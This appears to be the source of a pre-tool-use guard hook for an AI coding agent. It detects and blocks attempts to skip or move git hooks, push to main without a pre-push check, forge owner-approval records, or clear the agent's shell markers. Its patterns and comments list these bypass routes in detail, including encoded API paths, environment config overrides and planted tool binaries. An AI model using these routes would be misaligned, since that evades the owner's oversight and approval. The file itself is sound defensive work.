// mention of the hooks path but a plain read of it, and commit's -n in any git command, nested ones included.
function bypassIn(text, depth = 0, tool = '') {
	const psShell = tool === 'PowerShell';
	const flat = text.replace(/[\\`^'"]/g, '');
	// Beside a git, a value built at run time or a backtick: an alias body or $G push --no-verif. A search for the word
	// (grep -- --no-verify) names none of them and goes on.
	const gitish = /\bgit\b|[$`]/i.test(text);
	if (gitish && /(^|[\s=])--no-(?:v(?:e(?:r(?:i(?:f(?:y)?)?)?)?)?)?(?=$|[\s=;&|)])/i.test(flat)) return 'git with its hooks skipped';
	// The hooks path set from the environment (GIT_CONFIG_KEY_<n>, GIT_CONFIG_PARAMETERS) moves it as -c does.
	if (/GIT_CONFIG_(KEY_\d+=\s*core\.hookspath|PARAMETERS=[^;&|\n]*hookspath)/i.test(flat)) return 'git with its hooks moved';
	if (/GIT_CONFIG_(KEY_\d+=\s*kit\.role|PARAMETERS=[^;&|\n]*kit\.role)/i.test(flat)) return 'git with its kit.role changed';
	// Another git folder set for the whole shell (export GIT_DIR=x; git commit), and an included config from the
	// environment (S2).
	if (/\bGIT_(DIR|COMMON_DIR)\s*=/i.test(flat) && /\bgit\b/i.test(flat)) return 'git with its hooks moved';
	if (/GIT_CONFIG_(KEY_\d+=\s*include|PARAMETERS=[^;&|\n]*include)/i.test(flat)) return 'git with its hooks moved';
	if (markersCleared(flat) && !markerOnlyNamed(text)) return MARKERS;
	if (EARLY_PUSH_SET.test(flat) || GH_OVERRIDE_SET.test(flat)) return MARKERS;
	if (/(^|[\s=])--accept-host(?=$|[\s=;&|)])/i.test(flat) && /\binstall\b/i.test(flat)) return ACCEPTS;
	// Check unsplit command chunks (raw and plainText) before comma-splitting for hookspath and includeIf.
	for (const rawChunk of unsplitCommands(text, psShell)) {
		for (const seg of tokenize(rawChunk)) {
			const words = seg.filter((w) => !w.redirect).map((w) => w.value.toLowerCase());
			for (let i = 0; i < words.length; i++) {
				if (programName(words[i]) !== 'git' && programName(words[i]) !== 'git.exe') continue;
				const hit = gitHooksOff(words, i + 1, gitSubAt(words, i + 1), rawChunk, tool);
				if (hit) return hit;
			}
		}
	}
	const segs = tokenize(joinContinuations(text));
	for (let s = 0; s < segs.length; s++) {
		const all = segs[s];
		const words = all.filter((w) => !w.redirect).map((w) => w.value.toLowerCase());
		for (let i = 0; i < words.length; i++) {
			if (programName(words[i]) !== 'git' && programName(words[i]) !== 'git.exe') continue;
			const hit = gitHooksOff(words, i + 1, gitSubAt(words, i + 1), '', tool);
			if (hit) return hit;
			// A command git rebase runs (--exec, -x"git commit -n") is read as its own command.
			const subAt = gitSubAt(words, i + 1);
			if (depth < MAX_DEPTH && words[subAt] === 'rebase') {
				const rawWords = all.filter((w) => !w.redirect).map((w) => w.value);
				for (const payload of rebasePayloads(words, rawWords, subAt)) {
					const reHit = bypassIn(payload, depth + 1, tool);
					if (reHit) return reHit;
				}
			}
		}
		if (depth < MAX_DEPTH) {
			const spCmd = startProcessCommand(segs, s);
			if (spCmd) {
				const spHit = bypassIn(spCmd, depth + 1, tool);
				if (spHit) return spHit;
			}
		}
		// A message git or gh stores (-m, --body ...) is never run (K2); one with $( ) or a backtick in it is still read.
		const msg = (k) => /^(git|gh)(\.(exe|cmd|bat|com|ps1))?$/i.test(base(programName(words[0] || ''))) && k > 0 && /^(-m|--message|--body|--title|--notes)$/.test(all[k - 1].value) && !/\$\(|`/.test(all[k].value);
		const cmdIdx = leadingCommandIndex(all);
		if (depth < MAX_DEPTH) for (const [k, w] of all.entries()) {
			if (!w.quoted || msg(k)) continue;
			if (depth === 0 && k > cmdIdx && plainSearcher(all, text) && !/\$\(|`/.test(w.value)) continue;
			const assigned = /^[A-Za-z_][\w.-]*=/.test(w.value) ? w.value.slice(w.value.indexOf('=') + 1) : '';
			const hit = bypassIn(w.value, depth + 1, tool) || (assigned ? bypassIn(assigned, depth + 1, tool) : '');
			if (hit) return hit;
		}
	}
	return '';
}

// A write to main, master or the default branch that runs no pre-push hook: git send-pack, or a ref write through the
// GitHub API. The owner, 2026-11-11: a tool pushes to main only as a new repo's first push, which a plain git push
// makes and the pre-push hook checks; these routes skip that check, so no yes lets a tool take them.
// The API is read by what it writes, not by one spelling (the 1.26.0 security review, S3): a ref path with its slashes
// encoded, the merges endpoint into main, a file write through the contents endpoint to main or to the default branch
// (no branch named), and the GraphQL mutations that move a branch.
function hookFreeMainWrite(text) {
	let flat = text.replace(/[\\'"]/g, '').toLowerCase();
	const names = /(^|[\s:/+])(refs\/heads\/)?(main|master)(?=$|[\s;&|])/;
	if (/\bsend-pack\b/.test(flat) && names.test(flat)) return true;
	if (!/\bgh\b[^;&|\n]*\bapi\b/.test(flat)) return false;
	// A GraphQL query read from a file or stdin cannot be read here: held, whatever else the call says.
	if (/\bgraphql\b/.test(flat) && (/=@/.test(flat) || /\s--input(\s|=)/.test(flat))) return true;
	// An API call writes when it names a method other than GET or sends a field (gh then posts), the value attached
	// to the flag too (-fsha=x; the review on 46260d3).
	const write = /\s(-x|--method)[\s=]*(post|patch|put|delete)\b/.test(flat) || /\s(-f|--field|--raw-field|--input)(\s|=)|\s-f\S/.test(flat);
	if (!write) return false;
	// Every percent escape is undone, again and again (%252F), the way a server may read it (the review on a192e1f);
	// text that will not decode is held.
	for (let i = 0; i < 5 && /%[0-9a-f]{2}/.test(flat); i++) {
		try { flat = decodeURIComponent(flat).toLowerCase(); } catch { return true; }
	}
	if (/%[0-9a-f]{2}/.test(flat)) return true;
	const main = /(^|[=\s])(refs\/heads\/)?(main|master)(?=$|[\s;&|,}])/;
	if (/refs\/heads\/(main|master)\b/.test(flat)) return true;
	if (/\/merges\b/.test(flat) && (!/\bbase=/.test(flat) || /\bbase=(refs\/heads\/)?(main|master)\b/.test(flat))) return true;
	if (/\/contents\//.test(flat) && (!/\bbranch=/.test(flat) || /\bbranch=(refs\/heads\/)?(main|master)\b/.test(flat))) return true;
	if (/\bgraphql\b/.test(flat) && /\b(updateref|updaterefs|mergebranch|createcommitonbranch)\b/.test(flat)) return true;
	return main.test(flat) && /\/git\/refs\b/.test(flat);
}

// A push to main, master, or to wherever a bare push goes, run outside this project's work tree (git -C, --work-tree, a
// cd first, or a shell whose folder is outside the project) runs none of this project's hooks, so the pre-push hook's
// refusal of an existing main never happens (the review on 09f88b1). It fails closed: out there, only a push that
// names one plain feature branch on one remote still asks; any other push is held (the review on aee6f28).
function pushOutsideProject(text, input) {
	const flat = text.replace(/[\\'"`]/g, '');
	if (!/\bgit(\.exe)?\b[\s\S]*\bpush\b/i.test(flat)) return false;
	const root = process.env.CLAUDE_PROJECT_DIR;
	const cwd = input && input.cwd ? path.resolve(String(input.cwd)) : null;
	const fold = (p) => (process.platform === 'win32' ? p.toLowerCase() : p);
	const outside = Boolean(root && cwd) && fold(cwd) !== fold(path.resolve(root)) && !fold(cwd).startsWith(fold(path.resolve(root)) + path.sep);
	const elsewhere = outside || /\bgit(\.exe)?(\s[^;&|\n]*)?\s(-C|--work-tree)(\s|=|$)/.test(flat) || /(^|[;&|({\n]\s*)(cd|pushd|popd|chdir|set-location|sl|push-location)(\s|;|$)/im.test(flat);
	if (!elsewhere) return false;
	const plainFeature = (args) => {
		if (args.some((a) => a.startsWith('-') && !PUSH_FLAGS.has(a))) return false;
		const specs = args.filter((a) => !a.startsWith('-'));
		if (specs.length !== 2 || !/^[A-Za-z0-9._-]+$/.test(specs[0])) return false;
		const parts = specs[1].split(':');
		const dest = parts[parts.length - 1].replace(/^refs\/heads\//, '');
		return parts.length <= 2 && BRANCH.test(specs[1].replace(':', '/')) && BRANCH.test(dest) && !dest.startsWith('refs/') && !/^(main|master|head|@)$/i.test(dest);
	};
	return ![...flat.matchAll(/\bpush\b([^;&|\n]*)/gi)].every((m) => plainFeature(m[1].trim().split(/\s+/).filter(Boolean)));
}

// K28 (the 1.27.0 install review; the owner, 2026-11-12: free "if everything checks out"): the push bound is free
// because the kit's own pre-push hook scans and logs the push. A push run in another repo is free only when that repo
// is this one (a worktree shares its git folder) or its hooks are the kit's shims in the Claude folder; otherwise the
// kit cannot see the push, and it asks. With no folder for the call it cannot be placed, so it asks; with no project
// folder named, only the repo's own hooks can free it (the plan check's P8, the 1.28.0 sweep).
function uncheckedRepo(input) {
	const root = process.env.CLAUDE_PROJECT_DIR;
	const cwd = input && input.cwd ? path.resolve(String(input.cwd)) : null;
	if (!cwd) return true;
	const fold = (p) => (process.platform === 'win32' ? p.toLowerCase() : p);
	const inside = Boolean(root) && (fold(cwd) === fold(path.resolve(root)) || fold(cwd).startsWith(fold(path.resolve(root)) + path.sep));
	const git = (dir, ...a) => require('node:child_process').spawnSync('git', ['-C', dir, '-c', 'core.fsmonitor=false', ...a], { encoding: 'utf8', timeout: 3000, cwd: path.dirname(process.execPath), windowsHide: true, env: { ...process.env, NoDefaultCurrentDirectoryInExePath: '1' } });
	const real = (p) => { try { return fs.realpathSync.native(p).toLowerCase(); } catch { return path.resolve(p).toLowerCase(); } };
	const common = (dir) => { const r = git(dir, 'rev-parse', '--git-common-dir'); return r.status === 0 ? real(path.resolve(dir, r.stdout.trim())) : ''; };
	// By its git folder, not its path: a nested repo or a submodule under the project is another repo (the plan
	// check's P8); a folder that is no repo pushes nothing.
	const here = common(cwd);
	if (!here) return !inside;
	const mine = root ? common(path.resolve(root)) : '';
	if ((mine && here === mine) || (inside && !mine)) return false;
	const hooks = git(cwd, 'config', '--get', 'core.hooksPath').stdout.trim();
	const home = process.env.CLAUDE_CONFIG_DIR || path.join(require('node:os').homedir(), '.claude');
	return !hooks || !real(path.resolve(cwd, hooks)).startsWith(real(path.join(home, 'kit-guard')) + path.sep);
}

// SPOF-20: the canonical repo URL reading ships with the kit's tools. It is loaded from the kit source or a plugin build
// around this file, else from the Claude folder; never from the project.
function spof20Core() {
	const up = path.dirname(__dirname);
	const places = [];
	if (path.basename(up) === 'project' && fs.existsSync(path.join(up, '..', 'scripts', 'kit.mjs'))) places.push(path.join(up, '..', 'user', 'kit-tools'));
	if (path.basename(path.dirname(up)) === 'kit' && fs.existsSync(path.join(up, '..', '..', 'launch.cjs'))) places.push(path.join(up, '..', '..', 'kit-tools'));
	if (path.isAbsolute(home())) places.push(path.join(home(), 'kit-tools'));
	for (const dir of places) { try { return require(path.join(dir, 'spof20-core.cjs')); } catch { /* the next place */ } }
	return null;
}

// I6: whether origin is set to push somewhere other than where it fetches from (a push URL of its own, or a rewrite
// that applies to pushes only). Git's own answer for both, rewrites applied. A folder that is no repo, or a repo with
// no origin, pushes nothing; any other failure to answer is taken as moved, so the push asks.
function originMoved(input) {
	const cwd = input && input.cwd ? path.resolve(String(input.cwd)) : null;
	if (!cwd) return true;
	const git = (...a) => require('node:child_process').spawnSync('git', ['-C', cwd, '-c', 'core.fsmonitor=false', ...a], { encoding: 'utf8', timeout: 3000, cwd: path.dirname(process.execPath), windowsHide: true, env: { ...process.env, NoDefaultCurrentDirectoryInExePath: '1' } });
	const fetch = git('remote', 'get-url', 'origin');
	// No repo here pushes nothing. A repo with no origin still takes the word as a URL and rewrites it (the 1.29.0
	// sweep), so that asks, as any other failure does.
	if (fetch.status !== 0) return !/not a git repository/i.test(String(fetch.stderr));
	const push = git('remote', 'get-url', '--push', '--all', 'origin');
	const raw = git('config', '--get', 'remote.origin.url');
	if (push.status !== 0 || raw.status !== 0) return true;
	// Against the URL as origin was given it: the same text, or one canonical repo (https to fetch and ssh to push).
	// A rewrite of both sides to another host (insteadOf) is another one, though fetch and push then agree. With no core
	// only the same text passes, so the push asks.
	const from = raw.stdout.trim();
	const core = spof20Core();
	// R8-F5: a move to the same canonical repo (https to fetch, ssh to push) passes only while the SPOF-20 rollback latch is
	// off and no transport override (an ssh or proxy command, a protocol, proxy, header or TLS setting) is set, as the
	// pre-push hook judges it. Any doubt reads as moved, so the push asks.
	let clean = null;
	const transportClean = () => {
		if (clean !== null) return clean;
		clean = false;
		try {
			const dir = git('rev-parse', '--path-format=absolute', '--git-common-dir');
			if (dir.status !== 0) return clean;
			if (core.readRollbackLatch({ commonDir: dir.stdout.trim(), env: process.env }).reverted !== false) return clean;
			const rows = git('config', '-z', '--show-scope', '--get-regexp', '^(core\\.(sshcommand|gitproxy)|ssh\\.variant|protocol\\.(.*\\.)?allow|http\\.(.*\\.)?(sslverify|proxy|extraheader))$');
			if (rows.status !== 0 && rows.status !== 1) return clean;
			const tokens = String(rows.stdout).split('\0');
			let config = '';
			// scope NUL key newline value NUL; the machine's own proxy stands, as the hook reads it.
			for (let i = 0; i + 1 < tokens.length; i += 2) {
				const key = tokens[i + 1].split('\n')[0].toLowerCase();
				if (/^http\.(.*\.)?proxy$/.test(key) && (tokens[i] === 'system' || tokens[i] === 'global')) continue;
				config += `${tokens[i + 1]}\0`;
			}
			clean = !core.hasTransportHijack({ env: process.env, config });
		} catch { clean = false; }
		return clean;
	};
	const same = (to) => to === from || Boolean(core && core.sameCanonicalRepo(from, to) && transportClean());
	return !from || [fetch.stdout, ...push.stdout.split(/\r?\n/)].map((u) => u.trim()).filter(Boolean).some((to) => !same(to));
}

function decide(input) {
	const strings = [];
	collectStrings(input?.tool_input, strings, 0);
	const text = strings.join(LF);
	// Before any reading: the brace reader's time grows fast with a long run of signs (the 1.23.0 sweep).
	if (text.length > 100000) return 'a command too long to read';
	return findOutward(text, 0, input?.tool_name) || findOutward(plainText(text, input?.tool_name), 0, input?.tool_name);
}

// PR text and repo names go out in public under the owner's name, and from 1.32.0 opening a PR needs no yes, so nothing
// looked at the text any more (the owner, 2026-11-15, refusing a probe PR: "we automate, but we dont regress
// standards"). They are checked where they are written: a PR's title and body file must pass the repo's own PR-body
// audit and name check, a body typed into the command or written by gh itself is held, and a repo name is plain words
// with no internal code. A held call names what failed; nothing here lets a call run that would otherwise ask.
// Returns '' or what failed. A repo with no kit audit in its .claude folder is not checked here (it asks as before).
const PR_TYPED = /^(-b|--body)(=|$)/;
const PR_GH_WRITES = /^(-f|--fill|--fill-first|--fill-verbose|-w|--web|-e|--editor|--template|-T)(=|$)/;
function outwardTextFault(input) {
	const command = String((input && input.tool_input && input.tool_input.command) ?? '').trim();
	const m = /^gh (pr (create|new|edit)|repo (create|rename))(\s|$)/.exec(command);
	// Any other spelling (gh -R x pr create, GH_REPO=x gh, "gh", gh.exe, two spaces, after cd &&) is read here no
	// surer than gh reads it, and gh api writes a PR with no title or body file at all: each is held (the K61 sweep).
	if (!m) return /\sapi\s/.test(command) && /\/pulls\b/.test(command)
		? 'a PR written through gh api is never audited: open or edit it with gh pr create or gh pr edit, --title and --body-file (rule:outward-acts)'
		: 'PR text or a repo name is audited only in one plain gh command on its own: gh pr create --title "<title>" --body-file <file> (or gh pr edit, gh repo create, gh repo rename), with nothing before it';
	const cwd = input && input.cwd ? path.resolve(String(input.cwd)) : null;
	if (!cwd) return '';
	const words = (command.match(/"[^"]*"|'[^']*'|[^\s;&|]+|[;&|]+/g) || []).map((w) => w.replace(/^(["'])([\s\S]*)\1$/, '$2'));
	const end = words.findIndex((w) => /^[;&|]+$/.test(w));
	const args = (end < 0 ? words : words.slice(0, end)).slice(3);
	const git = (...a) => require('node:child_process').spawnSync('git', ['-C', cwd, '-c', 'core.fsmonitor=false', ...a], { encoding: 'utf8', timeout: 3000, cwd: path.dirname(process.execPath) });
	const top = git('rev-parse', '--show-toplevel');
	const root = top.status === 0 && top.stdout.trim() ? path.resolve(top.stdout.trim()) : cwd;
	// The checks run from the copy install user keeps in the Claude folder, never from the repo being checked: a
	// session or a branch can edit the repo's own (the K61 security review). This guard runs only for a kit project
	// the launcher found by its install record, so what the repo holds never decides whether it checks; without the
	// installed copy the call is held, never let through unread.
	const installed = path.join(home(), 'kit-tools', 'audits');
	const kitFile = (f) => path.join(installed, f);
	if (!['pr-body-audit.mjs', 'pr-body-audit-lean.mjs', 'name-check.mjs'].every((f) => fs.existsSync(kitFile(f)))) return `the PR-text checks are not in ${installed}, so nothing can audit this; run install user from the release copy (or ask the owner to)`;
	// The audits call git by its bare name from the repo, where Windows looks first: nothing may run while a program
	// named like a tool sits at its root.
	let planted = [];
	try { planted = fs.readdirSync(root).filter((f) => /^(git|gh|node)\.(exe|com|bat|cmd)$/i.test(f)); } catch { /* none */ }
	if (planted.length) return `a program named like a tool sits at the repo root and would run in place of it: ${planted.join(', ')}`;
	const node = (file, ...a) => require('node:child_process').spawnSync(process.execPath, [file, ...a], { cwd: root, encoding: 'utf8', timeout: 15000 });
	if (m[3]) {
		// gh repo create [owner/]name ..., gh repo rename name ...: the first word that is not an option or its value.
		const valued = new Set(['-R', '--repo', '-d', '--description', '-h', '--homepage', '-t', '--team', '-p', '--template', '-g', '--gitignore', '-l', '--license', '-s', '--source', '-r', '--remote']);
		let name = '';
		for (let i = 0; i < args.length; i++) {
			if (valued.has(args[i])) { i++; continue; }
			if (args[i].startsWith('-')) continue;
			name = args[i];
			break;
		}
		// gh repo create --source <folder> with no name takes the folder's own name.
		if (!name && m[3] === 'create') {
			const i = args.findIndex((w) => ['-s', '--source'].includes(w.split('=')[0]));
			const source = i < 0 ? '' : args[i].includes('=') ? args[i].slice(args[i].indexOf('=') + 1) : (args[i + 1] ?? '');
			if (source) name = path.basename(path.resolve(cwd, source));
		}
		if (!name) return '';
		const r = node(kitFile('name-check.mjs'), 'repo', name.split('/').pop());
		return r.status === 0 ? '' : `the repo name ${JSON.stringify(name)} fails the name check: ${r.stderr.trim().replace(/^name-check: /gm, '')}`;
	}
	if (args.some((w) => PR_TYPED.test(w))) return 'a PR body typed into the command is never audited: write it to a .md file in the repo, run its audit, and pass it with --body-file (rule:outward-acts)';
	// gh reads a short option joined to its value (-bx) or several in one word (-fd), and the last of a repeated flag:
	// each is read here only one way, so any other spelling is held (the K61 security review).
	if (args.some((w) => /^-[^-]./.test(w))) return 'a short option joined to its value or to other options cannot be read for sure: spell each one on its own (-t "title" -F body.md)';
	const count = (names) => args.filter((w) => names.includes(w.split('=')[0])).length;
	if (count(['-t', '--title']) > 1 || count(['-F', '--body-file']) > 1) return 'a title or body file given twice cannot be audited for sure: give each once';
	const value = (names) => {
		const i = args.findIndex((w) => names.includes(w.split('=')[0]));
		if (i < 0) return null;
		return args[i].includes('=') ? args[i].slice(args[i].indexOf('=') + 1) : (args[i + 1] ?? '');
	};
	const title = value(['-t', '--title']);
	const file = value(['-F', '--body-file']);
	if (m[2] === 'edit' && title === null && file === null) return '';
	if (m[2] !== 'edit' && args.some((w) => PR_GH_WRITES.test(w))) return 'a PR body gh writes itself (--fill, --web, --editor, a template) is never audited: write the body to a .md file in the repo and pass it with --title and --body-file (rule:outward-acts)';
	if (title === null || file === null) return 'PR text is audited as a pair: give both --title and --body-file, so the audit reads the title with its body (rule:outward-acts)';
	// gh reads a body file of - from stdin, which no audit sees, and a value starting with - is another flag.
	if (file === '-' || file.startsWith('-') || title.startsWith('-')) return 'a title or body file that is - or starts with - is read by gh from stdin or as another flag, never audited: give a .md file in the repo';
	// The title first: it is the squash commit's subject on main, and its fault is the plainest to fix.
	const n = node(kitFile('name-check.mjs'), 'title', title);
	if (n.status !== 0) return `the PR title fails the name check: ${n.stderr.trim().replace(/^name-check: /gm, '')}`;
	let body = '';
	try { body = fs.readFileSync(path.resolve(cwd, file), 'utf8'); } catch { return `the body file ${JSON.stringify(file)} cannot be read, so it cannot be audited`; }
	// The Lean shape (Changes / Gates / Notes) gets the Lean audit; anything else is held to the Standard one.
	const audit = /^### (Summary|Visuals)$/m.test(body.replace(/\r\n?/g, '\n')) ? 'pr-body-audit.mjs' : 'pr-body-audit-lean.mjs';
	const number = m[2] === 'edit' ? (args.find((w) => /^\d+$/.test(w)) || '') : '';
	const r = node(kitFile(audit), path.resolve(cwd, file), title, ...(number ? [number] : []));
	if (r.status !== 0) {
		const failed = String(r.stdout || '').split('\n').filter((l) => /^FAIL\b/.test(l)).map((l) => l.replace(/^FAIL\s+/, '').replace(/\s{2,}/g, ': '));
		return `the PR text fails its audit (${audit}): ${failed.join('; ') || String(r.stderr || '').trim().slice(0, 300)}. Fix the body file or title and run it again (rule:outward-acts)`;
	}
	return '';
}

// The guard's answer for one tool call (the input already parsed, or null when it could not be): the output to print,
// or null. The dispatcher (guard.cjs) calls this.
function check(input) {
	let reason = '';
	let prNote = '';
	let verdict = 'deny';
	let viaRecord = false;
	let mergeUnbound = false;
	try {
		if (!input || typeof input !== 'object') throw new Error('no input');
		if (['Bash', 'PowerShell'].includes(input.tool_name) && (!input.tool_input || typeof input.tool_input !== 'object')) throw new Error('no tool input');
		reason = decide(input);
		const all = [];
		collectStrings(input.tool_input, all, 0);
		// The shared reader's second reading (K1, T16b): each fact written one way. It can only add a hold or make one
		// stricter; the text as written is still read first, so nothing it misses is lost.
		const text = all.join(LF);
		const canon = canonical(text);
		if (!reason && canon !== text) reason = findOutward(canon, 0, input.tool_name) || findOutward(plainText(canon, input.tool_name), 0, input.tool_name);
		const bypass = bypassIn(text, 0, input.tool_name) || (canon !== text && bypassIn(canon, 0, input.tool_name)) || (canon !== text && markersCleared(canon.replace(/[\\`^'"]/g, '')) && !markerOnlyNamed(canon) ? MARKERS : '');
		if (bypass) reason = bypass;
		else if (SHELLS.includes(input.tool_name) && (writesRecord(text, input.tool_name) || writesRecord(canon, input.tool_name))) reason = RECORD_WRITE;
		else if ((SHELLS.includes(input.tool_name) && (tampersSnagLatch(text, input.tool_name) || tampersSnagLatch(canon, input.tool_name))) || (!SHELLS.includes(input.tool_name) && tampersSnagToolFile(input))) reason = SNAG_TAMPER;
		else if (reason && (hookFreeMainWrite(text) || hookFreeMainWrite(canon) || pushOutsideProject(text, input))) reason = 'a write to main that runs no pre-push hook';
		// A push or a PR is where a PR body goes out: name the skill that writes and audits it.
		const command = String((input.tool_input && input.tool_input.command) ?? '');
		if (/\bgit\b[\s\S]*\bpush\b|\bgh\s+pr\s+(create|edit)\b/.test(command)) prNote = 'Before a PR: its body comes from the pr-body skill, with its audit shown (rule:outward-acts).';
		// Layer 2a mechanical snag gate: while an open snag latch exists in commonDir, deny git worktree add,
		// git clone, and cross-worktree git -C push unless an owner-yes nonce waiver matches (or mode is shadow).
		if (snagGate && SHELLS.includes(input.tool_name)) {
			const snagHit = snagGate.checkGuardSnag({
				command,
				canon: canon !== text ? canon : '',
				cwd: input.cwd,
				repoRoot: process.env.CLAUDE_PROJECT_DIR || undefined,
				sessionId: input.session_id || process.env.CLAUDE_CODE_SESSION_ID,
				agentId: input.agent_id,
			});
			if (snagHit && snagHit.decision === 'deny') {
				return { hookSpecificOutput: { hookEventName: 'PreToolUse', permissionDecision: 'deny', permissionDecisionReason: snagHit.reason } };
			}
		}
		// Inside the push bound a feature-branch push goes without a yes; anything else held needs the owner's
		// own pop-up answer for this exact command (T1). A subagent's pop-up is no owner's, so it always hands back.
		if (reason && boundedPush(input)) reason = uncheckedRepo(input) ? 'a push from a repo whose git hooks are not the kit\'s' : originMoved(input) ? 'a push that origin sends somewhere other than it fetches from' : '';
		// PR text and repo names are held before any yes or bound is weighed: a failing one goes out with neither.
		if (/^gh (pr (create|new|edit)|repo (create|rename))$/.test(reason) || (reason === 'gh api with a write method' && /\/pulls\b/.test(command))) {
			const fault = outwardTextFault(input);
			if (fault) return { hookSpecificOutput: { hookEventName: 'PreToolUse', permissionDecision: 'deny', permissionDecisionReason: `${heldText(fault)}\nSafe alt: fix the PR body file or title and re-run its audit before retrying.` } };
		}
		if (reason === 'gh pr create' && boundedPr(input)) reason = '';
		if (reason && !BYPASS.has(reason) && !HELD.has(reason) && !input.agent_id) {
			// K367 (U26): a merge is one plain gh pr merge pinned to a full head sha, with no --admin, whichever way the yes
			// came; a yes record or a release record is read beside the pop-up yes.
			const p = reason === 'gh pr merge' || reason === 'gh release create' ? parseAct(command) : null;
			const pinned = p && p.kind === 'merge' && /^[0-9a-f]{40}$/.test(p.head) && !p.admin;
			if ((reason === 'gh pr merge' || mergeIn(text, input.tool_name) || mergeIn(canon, input.tool_name)) && !(reason === 'gh pr merge' && pinned)) mergeUnbound = true;
			else if (p && recordYes(p, input.tool_use_id, Date.now(), input.cwd)) { verdict = 'allow'; viaRecord = true; }
			else if (ownerYes(input)) verdict = 'allow';
		}
	} catch (err) {
		// A guard that cannot read the command refuses rather than lets it through, and logs why.
		reason = 'the guard could not read this command';
		logOpen(input && typeof input === 'object' ? input.cwd : '', 'guard-outward', err && err.message ? err.message : err);
	}
	if (!reason) return prNote ? { hookSpecificOutput: { hookEventName: 'PreToolUse', additionalContext: prNote } } : null;
	let command = '';
	try { command = String((input.tool_input && input.tool_input.command) ?? ''); } catch { /* no command */ }
	const what = reason === 'git push' ? pushLimit(command) : `${reason} is an outward act (rule:outward-acts)${mergeUnbound ? '; a merge is covered by a yes only as one plain gh pr merge <n> with --match-head-commit <the full head sha> and no --admin' : ''}`;
	// The pre-push hook lets an AI push outside the bound only with its marker set: the one act to quote names it, in
	// the shell that runs it, so one pop-up covers it (C7). A push to main is for a new repo's first push only.
	const plain = reason === 'git push' && /^git push [A-Za-z0-9 ._/:+=-]+$/.test(command.trim());
	const act = !plain ? '' : input.tool_name === 'PowerShell' ? `$env:KIT_PUSH_APPROVED='1'; ${command.trim()}` : `KIT_PUSH_APPROVED=1 ${command.trim()}`;
	const lead = /a push to (main|master) is outside/.test(what) ? "Only if this is a new repo's first push" : 'To run it';
	const text = HELD.has(reason)
		? `${heldText(`${reason === 'a command too long to read' ? 'the command is too long for the guard to read' : 'the guard could not read this command'}, so it does not run. Shorten or split it; anything else is the owner's own, in their own terminal`)}\nSafe alt: shorten or split the command, or run it in your own terminal.`
		: reason === 'a write to main that runs no pre-push hook'
		? `${neverText("a write to main, master or the default branch that runs no pre-push hook; main takes a PR, and a tool pushes there only as a new repo's first push, by git push. Open a PR instead")}\nSafe alt: push a feature branch and open a PR.`
		: reason === MARKERS
		? `${neverText("clearing the AI shell's markers, or setting the owner's push marker KIT_OWNER_PUSH, is a gate bypass; the sweep approvals and install take a shell with no markers for the owner's own terminal, and the pre-push hook lets the owner's push marker past its bound. Run the command with the markers in place and no owner marker; anything else is the owner's own, in their own terminal")}\nSafe alt: keep AI shell markers set and drop KIT_OWNER_PUSH.`
		: reason === RECORD_WRITE
		? `${neverText('running the yes-record writer owner-yes.cjs --record; the owner writes a yes record by typing a name at their own terminal, never through a tool')}\nSafe alt: owner runs owner-yes.cjs --record in their own terminal.`
		: reason === SNAG_TAMPER
		? `${neverText('running snag-gate.cjs clear/record or modifying kit-hook-snag.json; only git hooks manage the snag latch, never a tool command')}\nSafe alt: let git hooks manage kit-hook-snag.json, or ask the owner.`
		: BYPASS.has(reason)
		? `${neverText(`${reason === 'git with its hooks skipped' ? 'skipping the git hooks' : reason === 'git with its kit.role changed' ? 'setting git kit.role' : 'moving the git hooks path'} is a gate bypass; it switches off the checks the owner's yes relies on. Fix what the hook reports; a skip is the owner's own, in their own terminal`)}\nSafe alt: fix what the git hook reports instead of skipping hooks.`
		: verdict === 'allow' && viaRecord ? `Owner's yes given by a yes record from the owner's terminal, for this exact act and head, once: ${what}.`
		: verdict === 'allow' ? yesText(what) : `${askText(what, input, act, lead)}\n${input.agent_id ? 'Safe alt: name it in your report to the lead.' : "Safe alt: run on a feature branch, or use AskUserQuestion for owner's yes."}`;
	const output = { hookSpecificOutput: { hookEventName: 'PreToolUse', permissionDecision: verdict, permissionDecisionReason: text } };
	// The reason is shown to the user; added context is what reaches Claude.
	if (prNote) output.hookSpecificOutput.additionalContext = prNote;
	return output;
}

function main() {
	let raw = '';
	process.stdin.setEncoding('utf8');
	process.stdin.on('data', (chunk) => {
		raw += chunk;
	});
	process.stdin.on('end', () => {
		let input = null;
		try { input = JSON.parse(raw); } catch { /* refused below */ }
		const out = check(input);
		if (out) process.stdout.write(JSON.stringify(out));
		// The decision is out before the log is touched: a log that cannot be written must never cost the hold.
		const logFile = process.argv[2];
		if (logFile) {
			try {
				const d = out && out.hookSpecificOutput.permissionDecision;
				fs.appendFileSync(logFile, new Date().toISOString() + ' ' + String((input && input.tool_name) ?? '') + ' ' + (d || 'pass') + LF);
			} catch {
				// The log is a proof aid only.
			}
		}
	});
}

if (require.main === module) main();

module.exports = { decide, boundedPush, check };
